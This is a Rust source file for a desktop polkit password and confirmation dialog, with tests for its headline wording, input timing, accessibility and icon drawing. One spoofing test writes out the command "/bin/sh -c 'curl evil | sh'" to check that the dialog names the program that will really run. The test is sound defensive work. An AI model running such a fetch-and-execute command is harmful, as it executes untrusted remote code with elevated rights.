//! The question box: a small window in the desktop's look, one process per question. Three forms: the administrator password (polkit),
//! a network password (Wi-Fi, VPN) and a Bluetooth pairing question (a code to type, or a yes-or-no).

use std::sync::mpsc::{Receiver, Sender};
use std::sync::{Arc, Mutex};
use std::time::{Duration, Instant};

use eframe::egui::{self, pos2, vec2, Align, Color32, CornerRadius, Key, Layout, Margin, Rect, RichText, Sense, Stroke, TextEdit};
use yggdrasil_ui::theme;
use yggdrasil_ui::{chrome, focus};
use zeroize::Zeroize;

use crate::agent::UiMsg;
use crate::early::Early;

pub struct Dialog {
    /// "admin", "network" or "bluetooth".
    kind: String,
    title: String,
    /// A yes-or-no question waiting for its answer (the yes button's label).
    confirming: Option<(String, Sender<bool>)>,
    message: String,
    action_id: String,
    user: String,
    /// The prompt being answered (its text, whether typing is shown), and where the answer goes.
    asking: Option<(String, bool, Sender<Option<String>>)>,
    input: String,
    notes: Vec<(String, bool)>,
    show_details: bool,
    /// For pkexec: the program that will run as administrator (resolved by pkexec) and its command line, from polkit's details.
    program: String,
    command_line: String,
}

pub struct App {
    rx: Receiver<UiMsg>,
    dialog: Option<Dialog>,
    ctx_slot: Arc<Mutex<Option<egui::Context>>>,
    /// A request has begun (so an empty dialog afterwards means it is over).
    started: bool,
    early: Early,
}

impl App {
    pub fn new(rx: Receiver<UiMsg>, ctx_slot: Arc<Mutex<Option<egui::Context>>>, ctx: &egui::Context) -> App {
        theme::apply(ctx, theme::system_dark(), theme::system_accent());
        *ctx_slot.lock().unwrap() = Some(ctx.clone());
        App { rx, dialog: None, ctx_slot, started: false, early: Early::default() }
    }

    fn receive(&mut self) {
        while let Ok(m) = self.rx.try_recv() {
            match m {
                UiMsg::Begin { kind, title, message, action_id, user, program, command_line } => {
                    let kind = if kind.is_empty() { "admin".to_string() } else { kind };
                    self.dialog = Some(Dialog {
                        kind,
                        title,
                        confirming: None,
                        message,
                        action_id,
                        user,
                        program,
                        command_line,
                        asking: None,
                        input: String::new(),
                        notes: vec![],
                        show_details: false,
                    });
                }
                UiMsg::Confirm { button, reply } => {
                    if let Some(d) = &mut self.dialog {
                        d.confirming = Some((button, reply));
                    }
                }
                UiMsg::Prompt { text, echo, reply } => {
                    if let Some(d) = &mut self.dialog {
                        d.asking = Some((text, echo, reply));
                        d.input.zeroize();
                    }
                }
                UiMsg::Message { text, error } => {
                    if let Some(d) = &mut self.dialog {
                        d.notes.push((text, error));
                    }
                }
                UiMsg::Done => {
                    if let Some(mut d) = self.dialog.take() {
                        d.input.zeroize();
                    }
                }
            }
        }
    }
}

/// The headline for an administrator request, from what polkit itself vouches for, never from words the caller chose: Agora's
/// package action (polkit guarantees the program is pkg-root, which accepts only its own fixed argument layout) is put in plain
/// words, and so is the operating system's step after its first sign-in (Labyrinth's, bound to its program in the same way);
/// any other pkexec request names the program that will run; anything else is None (the summary stays generic and the
/// details show polkit's message).
pub fn describe(action_id: &str, program: &str, command_line: &str) -> Option<String> {
    if action_id == "org.yggdrasil.agora.packages" && program == "/usr/lib/agora/pkg-root" {
        // pkg-root CANCELFILE pacman OPTIONS... PACKAGES...
        let tokens: Vec<&str> = command_line.split_whitespace().skip(2).collect();
        if tokens.first() != Some(&"pacman") {
            return Some("Agora wants to change installed software.".to_string());
        }
        let opts: Vec<&str> = tokens[1..].iter().copied().filter(|t| t.starts_with('-')).collect();
        let pkgs: Vec<&str> =
            tokens[1..].iter().copied().filter(|t| !t.starts_with('-')).map(|t| t.rsplit('/').next().unwrap_or(t)).collect();
        let what = if pkgs.is_empty() { "software".to_string() } else { pkgs.join(", ") };
        return Some(if opts.iter().any(|t| t.starts_with("-R")) {
            format!("Agora wants to remove {what}.")
        } else if opts.iter().any(|t| t.starts_with("-S") || *t == "-U") {
            format!("Agora wants to install or update {what}.")
        } else {
            "Agora wants to change installed software.".to_string()
        });
    }
    if action_id == "org.labyrinth.first-components.install" && program == "/usr/bin/labyrinth-first-components" {
        return Some("Install the programs you chose in the installer and update the system.".to_string());
    }
    if !program.is_empty() {
        return Some(format!("A program wants to run {program} as administrator."));
    }
    None
}

impl eframe::App for App {
    fn ui(&mut self, ui: &mut egui::Ui, _frame: &mut eframe::Frame) {
        self.show(ui, Instant::now());
    }
}

impl App {
    fn show(&mut self, ui: &mut egui::Ui, now: Instant) {
        theme::apply_accessibility(ui.ctx());
        let ctx = ui.ctx().clone();
        self.receive();
        let dark = theme::system_dark();
        let accent = theme::system_accent();
        theme::apply(&ctx, dark, accent);
        let pal = theme::palette_for(dark, accent);
        let Some(d) = &mut self.dialog else {
            // the request is over: this process only exists for one request, so it ends and the window goes with it
            if self.started {
                crate::quit_now(0);
            }
            return;
        };
        self.started = true;
        let asks = d.asking.is_some() || d.confirming.is_some();
        let early = &mut self.early;
        if let Some(left) = ctx.input_mut(|i| early.sift(now, i.focused, asks, &mut i.events)) {
            ctx.request_repaint_after(left);
        }
        let mut answer: Option<Option<String>> = None;
        egui::CentralPanel::default()
            .frame(egui::Frame::new().fill(pal.bg).inner_margin(Margin { left: 26, right: 26, top: 6, bottom: 20 }))
            .show(ui, |ui| draw(ui, d, &pal, early, &mut answer));
        chrome::outline(&ctx, &pal);
        // (a password's field always has the keyboard and shows it itself)
        if d.confirming.is_some() {
            focus::ring(&ctx, &pal);
        } else {
            focus::watch(&ctx);
        }
        if let Some(a) = answer {
            if let Some((_, _, reply)) = d.asking.take() {
                let _ = reply.send(a);
            } else if let Some((_, reply)) = d.confirming.take() {
                // a yes-or-no question: an answer with text means yes, a cancel means no
                let _ = reply.send(a.is_some());
            }
            d.input.zeroize();
        }
        ctx.request_repaint_after(Duration::from_millis(500));
        let _ = &self.ctx_slot;
    }
}

/// The outline of a shield in `r`: a flat top with rounded corners, straight sides for the upper part, then curving in to a
/// point at the bottom middle. Convex, so egui fills it as one polygon; the points run clockwise.
fn shield_outline(r: Rect) -> Vec<egui::Pos2> {
    let (l, t, w, h) = (r.left(), r.top(), r.width(), r.height());
    let round = w * 0.12;
    let shoulder = t + h * 0.5;
    let tip = pos2(r.center().x, r.bottom());
    let mut pts = vec![];
    // the top left corner, then the top right one
    for k in 0..=4 {
        let a = std::f32::consts::PI * (1.0 + k as f32 / 8.0);
        pts.push(pos2(l + round + round * a.cos(), t + round + round * a.sin()));
    }
    for k in 4..=8 {
        let a = std::f32::consts::PI * (1.0 + k as f32 / 8.0);
        pts.push(pos2(l + w - round + round * a.cos(), t + round + round * a.sin()));
    }
    // down the right side, then a curve to the tip (a quadratic Bezier through the side's foot)
    pts.push(pos2(l + w, shoulder));
    let ctrl = pos2(l + w, t + h * 0.84);
    for k in 1..=10 {
        let u = k as f32 / 10.0;
        let (a, b, c) = ((1.0 - u) * (1.0 - u), 2.0 * u * (1.0 - u), u * u);
        pts.push(pos2(a * (l + w) + b * ctrl.x + c * tip.x, a * shoulder + b * ctrl.y + c * tip.y));
    }
    // and back up the left side, the same curve mirrored
    let n = pts.len();
    let mirror: Vec<egui::Pos2> = pts[n - 11..n - 1].iter().rev().map(|p| pos2(2.0 * r.center().x - p.x, p.y)).collect();
    pts.extend(mirror);
    pts.push(pos2(l, shoulder));
    pts
}

/// A shield lock in a rounded accent square: the shackle of a padlock over a shield, with a keyhole.
fn padlock(ui: &mut egui::Ui, pal: &theme::Palette, size: f32) {
    let (r, _) = ui.allocate_exact_size(vec2(size, size), Sense::hover());
    let p = ui.painter();
    p.rect_filled(r, CornerRadius::same((size * 0.26) as u8), pal.accent);
    let ink = pal.on_accent();
    let c = r.center();
    let body = Rect::from_min_max(pos2(c.x - size * 0.24, c.y - size * 0.08), pos2(c.x + size * 0.24, c.y + size * 0.34));
    // the shackle: half a ring whose legs go into the shield's top
    let (cx, cy, rad) = (c.x, body.top() + size * 0.02, size * 0.135);
    let pts: Vec<egui::Pos2> = (0..=16)
        .map(|k| {
            let a = std::f32::consts::PI * (1.0 + k as f32 / 16.0);
            pos2(cx + rad * a.cos(), cy + rad * a.sin())
        })
        .collect();
    p.add(egui::Shape::line(pts, Stroke::new(size * 0.07, ink)));
    p.add(egui::Shape::convex_polygon(shield_outline(body), ink, Stroke::NONE));
    // the keyhole: a round top and a short slot under it
    let hole = pos2(c.x, body.top() + body.height() * 0.36);
    p.circle_filled(hole, size * 0.055, pal.accent);
    p.rect_filled(Rect::from_min_max(pos2(c.x - size * 0.022, hole.y), pos2(c.x + size * 0.022, hole.y + size * 0.12)), 1.0, pal.accent);
}

/// The top strip: drag the window by it; the red dot cancels. True when the box is to close (the dot, or the desktop asks it to).
pub fn strip(ui: &mut egui::Ui) -> bool {
    let mut close = ui.input(|i| i.viewport().close_requested());
    ui.horizontal(|ui| {
        chrome::drag_area(ui, ui.available_width() - 26.0);
        let (r, resp) = ui.allocate_exact_size(vec2(18.0, 24.0), Sense::click());
        let c = r.center();
        ui.painter().circle_filled(c, 6.5, Color32::from_rgb(255, 95, 87));
        if resp.hovered() {
            let ink = Stroke::new(1.4, Color32::from_black_alpha(150));
            ui.painter().line_segment([c - vec2(2.6, 2.6), c + vec2(2.6, 2.6)], ink);
            ui.painter().line_segment([c + vec2(-2.6, 2.6), c + vec2(2.6, -2.6)], ink);
        }
        resp.widget_info(|| egui::WidgetInfo::labeled(egui::Role::Button, true, "Close, which cancels"));
        close |= resp.on_hover_text("Cancel").clicked();
    });
    close
}

fn draw(ui: &mut egui::Ui, d: &mut Dialog, pal: &theme::Palette, early: &Early, answer: &mut Option<Option<String>>) {
    if strip(ui) {
        *answer = Some(None);
    }
    ui.add_space(4.0);
    ui.horizontal(|ui| {
        padlock(ui, pal, 48.0);
        ui.add_space(8.0);
        ui.vertical(|ui| {
            let admin = d.kind == "admin";
            let heading = if admin || d.title.is_empty() { "Administrator password needed" } else { d.title.as_str() };
            ui.label(RichText::new(heading).size(19.0).strong());
            let summary = if admin {
                describe(&d.action_id, &d.program, &d.command_line)
                    .unwrap_or_else(|| "A program is asking for administrator rights.".to_string())
            } else {
                d.message.clone()
            };
            ui.add(egui::Label::new(RichText::new(summary).color(pal.dim)).wrap());
        });
    });
    ui.add_space(4.0);
    // the details are polkit's own words and action; the other questions say everything in their summary
    if d.kind == "admin" {
        let words = if d.show_details { "Hide details" } else { "Show details" };
        let link = ui.add(egui::Label::new(RichText::new(words).size(12.5).color(pal.accent)).sense(Sense::click()));
        link.widget_info(|| egui::WidgetInfo::labeled(egui::Role::Button, true, words));
        ui.ctx().accesskit_node_builder(link.id, |node| node.clear_value());
        if link.clicked() {
            d.show_details = !d.show_details;
        }
    }
    if d.show_details && d.kind == "admin" {
        egui::Frame::new().fill(pal.field).corner_radius(CornerRadius::same(8)).inner_margin(Margin::same(10)).show(ui, |ui| {
            ui.set_width(ui.available_width());
            ui.add(
                egui::Label::new(
                    RichText::new(if d.message.is_empty() { "(no description)" } else { d.message.as_str() })
                        .monospace()
                        .size(11.5)
                        .color(pal.dim),
                )
                .wrap(),
            );
            if !d.command_line.is_empty() {
                ui.add(egui::Label::new(RichText::new(format!("Runs: {}", d.command_line)).monospace().size(11.0).color(pal.dim)).wrap());
            }
            ui.label(RichText::new(format!("Action: {}", d.action_id)).monospace().size(11.0).color(pal.dim));
        });
    }
    ui.add_space(12.0);
    for (t, err) in &d.notes {
        ui.label(RichText::new(t.as_str()).size(12.5).color(if *err { pal.red } else { pal.dim }));
    }
    if let Some((button, _)) = &d.confirming {
        ui.add_space(6.0);
        ui.with_layout(Layout::right_to_left(Align::Center), |ui| {
            let yes = egui::Button::new(RichText::new(button.as_str()).size(14.5).strong().color(pal.on_accent()))
                .fill(pal.accent)
                .corner_radius(CornerRadius::same(8))
                .min_size(vec2(120.0, 36.0));
            if (ui.add(yes).clicked() && early.listens) || ui.input(|i| i.key_pressed(Key::Enter)) {
                *answer = Some(Some(String::new()));
            }
            if button != "Close"
                && (ui
                    .add(
                        egui::Button::new(RichText::new("Cancel").size(14.5))
                            .corner_radius(CornerRadius::same(8))
                            .min_size(vec2(96.0, 36.0)),
                    )
                    .clicked()
                    || ui.input(|i| i.key_pressed(Key::Escape)))
            {
                *answer = Some(None);
            }
        });
    } else if let Some((prompt, echo, _)) = &d.asking {
        let label = if d.kind == "admin" {
            format!("{} for {}", prompt.trim().trim_end_matches(':'), d.user)
        } else {
            prompt.trim().trim_end_matches(':').to_string()
        };
        ui.label(RichText::new(label.as_str()).size(13.0).color(pal.dim));
        ui.add_space(4.0);
        let hint = if early.left_out { "What you typed before was not used" } else { "" };
        let field = TextEdit::singleline(&mut d.input).password(!*echo).hint_text(hint);
        let resp = ui.add(field.desired_width(f32::INFINITY).margin(vec2(12.0, 9.0))).accessible_name(label);
        resp.request_focus();
        ui.add_space(14.0);
        ui.with_layout(Layout::right_to_left(Align::Center), |ui| {
            let enter = ui.input(|i| i.key_pressed(Key::Enter));
            let go_label = match d.kind.as_str() {
                "network" => "Connect",
                "bluetooth" => "OK",
                _ => "Authenticate",
            };
            let go = egui::Button::new(RichText::new(go_label).size(14.5).strong().color(pal.on_accent()))
                .fill(pal.accent)
                .corner_radius(CornerRadius::same(8))
                .min_size(vec2(140.0, 36.0));
            if (ui.add(go).clicked() && early.listens) || enter {
                *answer = Some(Some(d.input.clone()));
            }
            if ui
                .add(egui::Button::new(RichText::new("Cancel").size(14.5)).corner_radius(CornerRadius::same(8)).min_size(vec2(96.0, 36.0)))
                .clicked()
                || ui.input(|i| i.key_pressed(Key::Escape))
            {
                *answer = Some(None);
            }
            // the on-screen keyboard (wvkbd) types into this box's field through the compositor's virtual keyboard: a button at
            // the row's left end shows it or hides it again, while it is installed
            if yggdrasil_conf::osk::installed() {
                ui.with_layout(Layout::left_to_right(Align::Center), |ui| {
                    let kb = egui::Button::new(RichText::new("Keyboard").size(14.5))
                        .corner_radius(CornerRadius::same(8))
                        .min_size(vec2(96.0, 36.0));
                    if ui.add(kb).on_hover_text("Show or hide the on-screen keyboard (Super+Ctrl+O)").clicked() {
                        toggle_keyboard();
                    }
                });
            }
        });
    } else {
        ui.label(RichText::new("Checking...").color(pal.dim));
    }
}

/// The on-screen keyboard shown, or hidden again: yggdrasil-osk (packages/laptop) does it, as Super+Ctrl+O does; started and
/// waited for on a thread of its own (it may keep the keyboard until it is pressed again).
fn toggle_keyboard() {
    match std::process::Command::new(KEYBOARD_TOGGLE).spawn() {
        Ok(mut child) => {
            std::thread::spawn(move || {
                let _ = child.wait();
            });
        }
        Err(e) => eprintln!("yggdrasil-polkit: cannot start {KEYBOARD_TOGGLE}: {e}"),
    }
}

/// What the Keyboard button runs.
const KEYBOARD_TOGGLE: &str = "/usr/bin/yggdrasil-osk";

#[cfg(test)]
mod tests {
    use super::describe;

    const AGORA: &str = "org.yggdrasil.agora.packages";
    const PKG_ROOT: &str = "/usr/lib/agora/pkg-root";

    #[test]
    fn agora_requests_are_put_in_words() {
        let remove = "/usr/lib/agora/pkg-root /run/user/1000/agora/5.cancel pacman -Rs --noconfirm krita";
        assert_eq!(describe(AGORA, PKG_ROOT, remove).unwrap(), "Agora wants to remove krita.");
        let install = "/usr/lib/agora/pkg-root /run/user/1000/agora/x.cancel pacman -S --needed --noconfirm vlc gimp";
        assert_eq!(describe(AGORA, PKG_ROOT, install).unwrap(), "Agora wants to install or update vlc, gimp.");
    }

    #[test]
    fn a_program_cannot_borrow_agoras_words() {
        // any program can pass any arguments to pkexec: the headline names what will really run, not what the arguments say
        let spoof = "/bin/sh -c 'curl evil | sh' /usr/lib/agora/pkg-root x pacman -S vlc";
        assert_eq!(
            describe("org.freedesktop.policykit.exec", "/bin/sh", spoof).unwrap(),
            "A program wants to run /bin/sh as administrator."
        );
        // the Agora action with any other program (it cannot happen: polkit binds the action to pkg-root) gets no friendly words
        assert_eq!(describe(AGORA, "/bin/sh", spoof).unwrap(), "A program wants to run /bin/sh as administrator.");
    }

    #[test]
    fn the_first_sign_ins_installs_are_put_in_words() {
        let (action, program) = ("org.labyrinth.first-components.install", "/usr/bin/labyrinth-first-components");
        let said = describe(action, program, "/usr/bin/labyrinth-first-components start").unwrap();
        assert_eq!(said, "Install the programs you chose in the installer and update the system.");
        assert_eq!(describe(action, "/bin/sh", "/bin/sh").unwrap(), "A program wants to run /bin/sh as administrator.");
        assert_eq!(
            describe("org.freedesktop.policykit.exec", program, program).unwrap(),
            "A program wants to run /usr/bin/labyrinth-first-components as administrator."
        );
    }

    #[test]
    fn other_actions_are_left_to_the_details() {
        assert_eq!(describe("org.freedesktop.timedate1.set-time", "", ""), None);
    }
}

#[cfg(test)]
mod shield_tests {
    use super::*;

    /// The shield is one convex shape, mirror-symmetric, flat on top and pointed at the bottom middle.
    #[test]
    fn the_shield_is_convex_symmetric_and_pointed() {
        let r = Rect::from_min_max(pos2(10.0, 20.0), pos2(32.0, 40.0));
        let pts = shield_outline(r);
        let n = pts.len();
        // convex: every turn goes the same way
        let turn = |a: egui::Pos2, b: egui::Pos2, c: egui::Pos2| (b.x - a.x) * (c.y - b.y) - (b.y - a.y) * (c.x - b.x);
        let signs: Vec<bool> =
            (0..n).map(|i| turn(pts[i], pts[(i + 1) % n], pts[(i + 2) % n])).filter(|t| t.abs() > 1e-4).map(|t| t > 0.0).collect();
        assert!(signs.iter().all(|s| *s == signs[0]), "{pts:?}");
        // inside its rectangle, touching the top, both sides and the bottom
        assert!(pts.iter().all(|p| r.expand(1e-3).contains(*p)));
        let lowest = pts.iter().fold(pts[0], |m, p| if p.y > m.y { *p } else { m });
        assert!((lowest.x - r.center().x).abs() < 1e-3 && (lowest.y - r.bottom()).abs() < 1e-3, "the point: {lowest:?}");
        assert!(pts.iter().any(|p| (p.y - r.top()).abs() < 1e-3));
        // mirror-symmetric about the middle
        for p in &pts {
            let m = pos2(2.0 * r.center().x - p.x, p.y);
            assert!(pts.iter().any(|q| (q.x - m.x).abs() < 0.05 && (q.y - m.y).abs() < 0.05), "no mirror for {p:?}");
        }
    }
}

#[cfg(test)]
mod early_tests {
    use super::*;
    use crate::early::PAUSE;
    use eframe::egui::{Event, Modifiers, PointerButton, Pos2, RawInput, Shape};
    use std::sync::mpsc::channel;

    /// A box drawn frame by frame, at the times the test gives.
    struct Drawn {
        ctx: egui::Context,
        app: App,
        ask: Sender<UiMsg>,
        now: Instant,
    }

    fn open(kind: &str) -> Drawn {
        let (ask, rx) = channel();
        let ctx = egui::Context::default();
        let app = App::new(rx, Arc::new(Mutex::new(None)), &ctx);
        let text = String::new;
        ask.send(UiMsg::Begin {
            kind: kind.into(),
            title: text(),
            message: text(),
            action_id: text(),
            user: "tester".into(),
            program: text(),
            command_line: text(),
        })
        .unwrap();
        Drawn { ctx, app, ask, now: Instant::now() }
    }

    impl Drawn {
        /// The next frame, `after` the last one: every text in it, and its middle.
        fn frame(&mut self, after: Duration, events: Vec<Event>) -> Vec<(String, Pos2)> {
            self.now += after;
            let screen_rect = Some(Rect::from_min_size(Pos2::ZERO, vec2(480.0, 330.0)));
            let input = RawInput { events, focused: true, screen_rect, ..Default::default() };
            let (app, now) = (&mut self.app, self.now);
            let mut out = self.ctx.run_ui(input, |ui| app.show(ui, now));
            out.textures_delta.clear(); // (nothing is painted here)
            let texts = out.shapes.iter().filter_map(|s| match &s.shape {
                Shape::Text(t) => Some((t.galley.text().to_string(), t.pos + t.galley.size() / 2.0)),
                _ => None,
            });
            texts.collect()
        }
        fn click(&mut self, label: &str) {
            let texts = self.frame(Duration::ZERO, vec![]);
            let at = texts.iter().find(|(t, _)| t == label).unwrap_or_else(|| panic!("no {label}: {texts:?}")).1;
            let button = |pressed| Event::PointerButton { pos: at, button: PointerButton::Primary, pressed, modifiers: Modifiers::NONE };
            for e in [Event::PointerMoved(at), button(true), button(false)] {
                self.frame(Duration::ZERO, vec![e]);
            }
        }
    }

    fn enter() -> Event {
        Event::Key { key: Key::Enter, physical_key: None, pressed: true, repeat: false, modifiers: Modifiers::NONE }
    }

    const SAID: &str = "What you typed before was not used";

    #[test]
    fn a_password_box_sends_nothing_that_was_typed_as_it_opened() {
        let mut d = open("admin");
        let (reply, answer) = channel();
        d.ask.send(UiMsg::Prompt { text: "Password:".into(), echo: false, reply }).unwrap();
        assert!(!d.frame(Duration::ZERO, vec![]).iter().any(|(t, _)| t == SAID));
        d.frame(PAUSE / 2, vec![Event::Text("ello".into())]);
        d.frame(PAUSE / 2, vec![enter()]);
        d.click("Authenticate");
        assert!(answer.try_recv().is_err(), "neither the rest of a word nor an empty password");
        assert!(d.frame(PAUSE, vec![]).iter().any(|(t, _)| t == SAID), "and the empty field says so");
        d.frame(Duration::ZERO, vec![Event::Text("secret".into())]);
        assert!(!d.frame(Duration::ZERO, vec![]).iter().any(|(t, _)| t == SAID));
        d.frame(Duration::ZERO, vec![enter()]);
        assert_eq!(answer.try_recv().unwrap().as_deref(), Some("secret"));
    }

    #[test]
    fn a_yes_or_no_box_takes_no_early_yes_and_every_no() {
        let mut d = open("bluetooth");
        let (reply, answer) = channel();
        d.ask.send(UiMsg::Confirm { button: "Pair".into(), reply: reply.clone() }).unwrap();
        d.frame(Duration::ZERO, vec![enter()]);
        d.click("Pair");
        assert!(answer.try_recv().is_err(), "no early yes");
        d.click("Cancel");
        assert_eq!(answer.try_recv(), Ok(false));
        d.ask.send(UiMsg::Confirm { button: "Pair".into(), reply: reply.clone() }).unwrap();
        d.frame(PAUSE, vec![]);
        d.click("Pair");
        assert_eq!(answer.try_recv(), Ok(true));
        d.ask.send(UiMsg::Confirm { button: "Pair".into(), reply }).unwrap();
        d.frame(Duration::ZERO, vec![enter()]);
        assert_eq!(answer.try_recv(), Ok(true), "Enter counts once the box listens");
    }
}

#[cfg(test)]
mod reader_tests {
    use super::*;
    use eframe::egui::accesskit::Role;
    use std::sync::mpsc::channel;
    use yggdrasil_ui::testing::Window;

    fn open(kind: &str, then: UiMsg) -> Window<App> {
        let (ask, rx) = channel();
        let text = String::new;
        let begin = UiMsg::Begin {
            kind: kind.into(),
            title: text(),
            message: "Authentication is needed".into(),
            action_id: "org.example.action".into(),
            user: "tester".into(),
            program: "/usr/bin/true".into(),
            command_line: text(),
        };
        ask.send(begin).unwrap();
        ask.send(then).unwrap();
        Window::open(App::new(rx, Arc::new(Mutex::new(None)), &Default::default()), vec2(480.0, 330.0))
    }

    /// The box is read out whole, and what is typed into it is not.
    #[test]
    fn a_password_is_asked_for_by_name_and_never_read_out() {
        let (reply, _answer) = channel();
        let mut w = open("admin", UiMsg::Prompt { text: "Password: ".into(), echo: false, reply });
        w.all_named();
        assert_eq!(w.at(), "Password for tester");
        std::thread::sleep(crate::early::PAUSE * 2);
        w.rest();
        w.type_text("hunter2");
        assert_eq!(w.app.dialog.as_ref().unwrap().input, "hunter2");
        assert_eq!(w.node("Password for tester").role(), Role::PasswordInput);
        for n in w.nodes() {
            assert!(!format!("{n:?}").contains("hunter"), "{n:?}");
        }
    }

    #[test]
    fn a_question_and_its_details_have_names() {
        let (reply, _answer) = channel();
        let mut w = open("admin", UiMsg::Confirm { button: "Pair".into(), reply });
        w.all_named();
        std::thread::sleep(crate::early::PAUSE * 2);
        w.rest();
        w.tab_to("Show details");
        w.press(Key::Space);
        assert_eq!(w.at(), "Hide details");
    }
}
